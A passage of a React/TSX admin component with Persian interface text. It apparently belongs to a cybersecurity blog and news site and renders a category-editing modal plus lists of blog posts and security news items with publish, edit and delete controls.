                className="w-full max-w-lg admin-surface border admin-border rounded-2xl p-6 space-y-5 admin-ink shadow-2xl animate-in zoom-in-95 duration-200"
                onClick={(e) => e.stopPropagation()}
                style={{ direction: "rtl" }}
              >
                <div className="flex items-center justify-between border-b admin-border pb-3">
                  <div className="flex items-center gap-2">
                    <FolderTree className="w-5 h-5 admin-accent" />
                    <h3 className="font-extrabold admin-ink text-base">
                      {editingCategory.name ? "ویرایش دسته‌بندی" : "افزودن دسته‌بندی جدید"}
                    </h3>
                  </div>
                  <button
                    onClick={() => setIsNewCategoryModal(false)}
                    className="p-1 rounded-lg admin-muted hover:admin-muted hover:admin-ink"
                  >
                    <X className="w-5 h-5" />
                  </button>
                </div>

                <form onSubmit={handleSaveCategory} className="space-y-4 text-xs">
                  <div className="space-y-1.5">
                    <label className="font-bold admin-ink admin-muted block">
                      نام دسته‌بندی (فارسی) *
                    </label>
                    <input
                      type="text"
                      required
                      value={editingCategory.name}
                      onChange={(e) =>
                        setEditingCategory({ ...editingCategory, name: e.target.value })
                      }
                      placeholder="مثال: حملات زنجیره تامین (Supply Chain)"
                      className="w-full admin-canvas border admin-border rounded-xl px-3.5 py-2.5 admin-ink focus:admin-accent-border focus:outline-none"
                    />
                  </div>

                  <div className="space-y-1.5">
                    <label className="font-bold admin-ink admin-muted block">
                      شناسه یکتا یا نامک انگلیسی (Slug)
                    </label>
                    <input
                      type="text"
                      value={editingCategory.slug}
                      onChange={(e) =>
                        setEditingCategory({ ...editingCategory, slug: e.target.value })
                      }
                      placeholder="مثال: supply-chain"
                      style={{ direction: "ltr", textAlign: "left" }}
                      className="w-full admin-canvas border admin-border rounded-xl px-3.5 py-2.5 admin-accent font-mono focus:admin-accent-border focus:outline-none"
                    />
                  </div>

                  <div className="space-y-1.5">
                    <label className="font-bold admin-ink admin-muted block">
                      بخش مجاز استفاده (دامنه دسته‌بندی)
                    </label>
                    <select
                      value={editingCategory.targetType || "all"}
                      onChange={(e) =>
                        setEditingCategory({
                          ...editingCategory,
                          targetType: e.target.value as "all" | "blog" | "news",
                        })
                      }
                      className="w-full admin-canvas border admin-border rounded-xl px-3.5 py-2.5 admin-ink"
                    >
                      <option value="all">عمومی (هم وبلاگ و هم اخبار امنیت)</option>
                      <option value="blog">فقط مقالات وبلاگ تخصصی</option>
                      <option value="news">فقط اخبار امنیت</option>
                    </select>
                  </div>

                  <div className="space-y-1.5">
                    <label className="font-bold admin-ink admin-muted block">
                      توضیحات کوتاه دسته‌بندی
                    </label>
                    <textarea
                      rows={3}
                      value={editingCategory.description || ""}
                      onChange={(e) =>
                        setEditingCategory({ ...editingCategory, description: e.target.value })
                      }
                      placeholder="شرح کوتاه درباره مقالات و اخباری که در این بخش منتشر می‌شوند..."
                      className="w-full admin-canvas border admin-border rounded-xl px-3.5 py-2.5 admin-ink"
                    />
                  </div>

                  <div className="flex items-center justify-end gap-3 pt-3 border-t admin-border">
                    <button
                      type="button"
                      onClick={() => setIsNewCategoryModal(false)}
                      className="px-4 py-2 rounded-xl admin-soft admin-ink admin-muted font-bold cursor-pointer"
                    >
                      انصراف
                    </button>
                    <button
                      type="submit"
                      disabled={saving}
                      className="flex items-center gap-1.5 px-5 py-2 rounded-xl admin-primary hover:admin-primary admin-ink font-bold cursor-pointer"
                    >
                      <Save className="w-4 h-4" />
                      <span>{saving ? "در حال ذخیره..." : "ذخیره دسته‌بندی"}</span>
                    </button>
                  </div>
                </form>
              </div>
            </div>
          )}
        </div>
      )}

      {/* Sub-tab 1: Blog Posts List */}
      {cmsSubTab === "blog" && (
        <div className="space-y-3">
          {loading ? (
            <div className="p-10 text-center text-xs admin-muted">
              در حال بارگذاری مقالات از دیتابیس...
            </div>
          ) : (
            blogPosts.map((post) => (
              <div
                key={post.id}
                className="rounded-2xl admin-surface border admin-border p-5 flex flex-col lg:flex-row lg:items-center justify-between gap-4"
              >
                <div className="space-y-1.5 min-w-0">
                  <div className="flex flex-wrap items-center gap-2 text-xs">
                    <span
                      className={`px-2 py-0.5 rounded-md font-bold text-[11px] ${
                        post.status === "published"
                          ? "admin-accent-soft admin-accent border admin-accent-border"
                          : "bg-amber-500/15 text-amber-400 border border-amber-500/30"
                      }`}
                    >
                      {post.status === "published" ? "منتشرشده" : "پیش‌نویس"}
                    </span>
                    {post.isFeatured && (
                      <span className="inline-flex items-center gap-1 text-[11px] font-bold text-amber-400">
                        <Star className="w-3.5 h-3.5 fill-amber-400" />
                        <span>مقاله ویژه سرخط</span>
                      </span>
                    )}
                    <span className="admin-muted">·</span>
                    <span className="admin-accent font-semibold">{post.category}</span>
                    <span className="admin-muted">·</span>
                    <span className="admin-muted">{post.date}</span>
                    <span className="admin-muted">·</span>
                    <span className="admin-muted flex items-center gap-1">
                      <Eye className="w-3.5 h-3.5" />
                      {post.views || 0} بازدید
                    </span>
                  </div>

                  <h3 className="text-sm sm:text-base font-bold admin-ink truncate">
                    {post.title}
                  </h3>
                  <p className="text-xs admin-muted line-clamp-1">{post.summary}</p>
                </div>

                <div className="flex flex-wrap items-center gap-2 shrink-0 text-xs">
                  {onOpenBlogPost && (
                    <button
                      onClick={() => onOpenBlogPost(post.slug)}
                      className="flex items-center gap-1 px-3 py-2 rounded-xl admin-canvas border admin-border hover:admin-accent-border admin-ink font-semibold cursor-pointer"
                    >
                      <ExternalLink className="w-3.5 h-3.5 admin-accent" />
                      <span>مشاهده صفحه مقاله</span>
                    </button>
                  )}

                  <button
                    onClick={() => handleToggleBlogStatus(post)}
                    className="px-3 py-2 rounded-xl admin-canvas border admin-border hover:admin-border admin-muted font-semibold cursor-pointer"
                  >
                    {post.status === "published" ? "تبدیل به پیش‌نویس" : "انتشار عمومی"}
                  </button>

                  <button
                    onClick={() => handleOpenEditBlog(post)}
                    className="flex items-center gap-1 px-3.5 py-2 rounded-xl admin-accent-soft border admin-accent-border admin-accent font-bold cursor-pointer"
                  >
                    <Edit3 className="w-3.5 h-3.5" />
                    <span>ویرایش کامل</span>
                  </button>

                  <button
                    onClick={() => handleDeleteBlog(post.id)}
                    className="p-2 rounded-xl bg-rose-500/10 border border-rose-500/30 text-rose-400 hover:bg-rose-500/20 cursor-pointer"
                    title="حذف مقاله"
                  >
                    <Trash2 className="w-4 h-4" />
                  </button>
                </div>
              </div>
            ))
          )}
        </div>
      )}

      {/* Sub-tab 2: Security News List */}
      {cmsSubTab === "news" && (
        <div className="space-y-3">
          {loading ? (
            <div className="p-10 text-center text-xs admin-muted">
              در حال بارگذاری اخبار امنیتی از دیتابیس...
            </div>
          ) : (
            newsArticles.map((article) => (
              <div
                key={article.id}
                className="rounded-2xl admin-surface border admin-border p-5 flex flex-col lg:flex-row lg:items-center justify-between gap-4"
              >
                <div className="space-y-1.5 min-w-0">
                  <div className="flex flex-wrap items-center gap-2 text-xs">
                    <span
                      className={`px-2 py-0.5 rounded-md font-bold text-[11px] ${
                        article.status === "published"
                          ? "admin-accent-soft admin-accent border admin-accent-border"
                          : "bg-amber-500/15 text-amber-400 border border-amber-500/30"
                      }`}
                    >
                      {article.status === "published" ? "منتشرشده" : "پیش‌نویس"}
                    </span>
                    <span className="font-mono font-bold text-rose-400">
                      [{article.severity}]
                    </span>
                    {article.isBreaking && (
                      <span className="inline-flex items-center gap-1 text-[11px] font-bold text-rose-400">
                        <Flame className="w-3.5 h-3.5" />
                        <span>سرخط فوری</span>
                      </span>
                    )}
                    <span className="admin-muted">·</span>
                    <span className="admin-accent font-semibold">
                      {article.categoryLabel}
                    </span>
                    <span className="admin-muted">·</span>
                    <span className="admin-muted">{article.date}</span>
                    <span className="admin-muted">·</span>
                    <span className="admin-muted">{article.views || 0} بازدید</span>
                  </div>

                  <h3 className="text-sm sm:text-base font-bold admin-ink truncate">
                    {article.title}
                  </h3>
                  <p className="text-xs admin-muted line-clamp-1">{article.summary}</p>
                </div>

                <div className="flex flex-wrap items-center gap-2 shrink-0 text-xs">
                  {onOpenNewsArticle && (
                    <button
                      onClick={() => onOpenNewsArticle(article.slug)}
                      className="flex items-center gap-1 px-3 py-2 rounded-xl admin-canvas border admin-border hover:admin-accent-border admin-ink font-semibold cursor-pointer"
                    >
                      <ExternalLink className="w-3.5 h-3.5 admin-accent" />
                      <span>مشاهده صفحه خبر</span>
                    </button>
                  )}

                  <button
                    onClick={() => handleToggleNewsStatus(article)}
                    className="px-3 py-2 rounded-xl admin-canvas border admin-border hover:admin-border admin-muted font-semibold cursor-pointer"
                  >
                    {article.status === "published" ? "تبدیل به پیش‌نویس" : "انتشار عمومی"}
                  </button>

                  <button
                    onClick={() => handleOpenEditNews(article)}
                    className="flex items-center gap-1 px-3.5 py-2 rounded-xl admin-accent-soft border admin-accent-border admin-accent font-bold cursor-pointer"
                  >
                    <Edit3 className="w-3.5 h-3.5" />
                    <span>ویرایش خبر</span>
                  </button>

                  <button
                    onClick={() => handleDeleteNews(article.id)}
                    className="p-2 rounded-xl bg-rose-500/10 border border-rose-500/30 text-rose-400 hover:bg-rose-500/20 cursor-pointer"
                    title="حذف خبر"
                  >
                    <Trash2 className="w-4 h-4" />
                  </button>
                </div>
              </div>
            ))
          )}
        </div>
      )}
    </div>
  );
};
